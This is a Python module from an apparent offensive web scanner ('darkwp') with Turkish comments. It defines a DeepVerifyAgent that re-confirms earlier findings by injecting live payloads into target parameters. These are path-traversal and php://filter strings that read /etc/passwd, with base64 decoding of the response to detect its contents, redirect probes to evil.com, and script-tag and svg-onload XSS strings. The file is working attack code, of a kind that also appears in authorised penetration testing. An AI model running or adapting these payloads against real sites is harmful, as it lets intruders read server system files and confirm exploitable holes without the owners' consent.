# agents/tier25.py — DeepVerify: LFI / Open Redirect / XSS icin 2. kanit
import sys, re, base64
dw = sys.modules.get("darkwp") or sys.modules.get("__main__")
Agent = dw.Agent


def _point_param(bus, f):
    url = f.get("url")
    txt = (f.get("detail") or "") + " " + (f.get("evidence") or "")
    m = re.search(r'param[=:]\s*([A-Za-z0-9_\-\[\]]+)', txt)
    param = m.group(1) if m else None
    for p in bus.points:
        if p.get("url") == url:
            d = p.get("data") or {}
            if param and param in d: return p, param
            if not param and d: return p, list(d.keys())[0]
    return None, None


class DeepVerifyAgent(Agent):
    name = "DeepVerifyAgent"
    def followup(self, bus, http):
        if bus.data.get("_deepverify"): return
        bus.data["_deepverify"] = True
        n = 0
        for f in list(bus.findings):
            cat = (f.get("category") or "").lower()
            nm = (f.get("name") or "").lower()
            try:
                if "lfi" in cat or "lfi" in nm:
                    if self._verify_lfi(bus, http, f): n += 1
                elif "redirect" in cat or "redirect" in nm:
                    if self._verify_redir(bus, http, f): n += 1
                elif "xss" in cat or "xss" in nm:
                    if self._verify_xss(bus, http, f): n += 1
            except Exception:
                pass
        if n:
            bus.log("  [verify] %d bulgu 2. kanitla dogrulandi (kesin)" % n)

    def _verify_lfi(self, bus, http, f):
        point, param = _point_param(bus, f)
        if not point or not param: return False
        for pl in ("../../../../../../etc/passwd", "....//....//....//....//etc/passwd",
                   "php://filter/convert.base64-encode/resource=/etc/passwd"):
            try: r = dw.inject(http, point, param, pl)
            except Exception: r = None
            txt = (r.text or "") if r else ""
            ok = "root:x:0:0" in txt
            if not ok and txt:
                for m in re.findall(r'[A-Za-z0-9+/=]{40,}', txt):
                    try:
                        if b"root:x:0:0" in base64.b64decode(m + "==="):
                            ok = True; break
                    except Exception: pass
            if ok:
                v = list(f.get("verification") or [])
                if "lfi_read" not in v: v.append("lfi_read")
                f["verification"] = v; f["confidence"] = "kesin"
                return True
        return False

    def _verify_redir(self, bus, http, f):
        point, param = _point_param(bus, f)
        if not point or not param: return False
        for pl in ("https://evil.com", "//evil.com"):
            try: r = dw.inject(http, point, param, pl, allow_redirects=False)
            except Exception: r = None
            if not r: continue
            loc = ""
            try: loc = (r.headers.get("location") or "")
            except Exception: pass
            if "evil.com" in loc.lower():
                v = list(f.get("verification") or [])
                if "redirect_confirmed" not in v: v.append("redirect_confirmed")
                f["verification"] = v; f["confidence"] = "kesin"
                return True
        return False

    def _verify_xss(self, bus, http, f):
        point, param = _point_param(bus, f)
        if not point or not param: return False
        for pl in ('\'><svg/onload=alert(1)>', '<svg/onload=alert(1)>', '\'><script>alert(1)</script>'):
            try: r = dw.inject(http, point, param, pl)
            except Exception: r = None
            if r and pl in (r.text or ""):
                v = list(f.get("verification") or [])
                if "payload_reflected" not in v: v.append("payload_reflected")
                f["verification"] = v; f["confidence"] = "kesin"
                return True
        return False
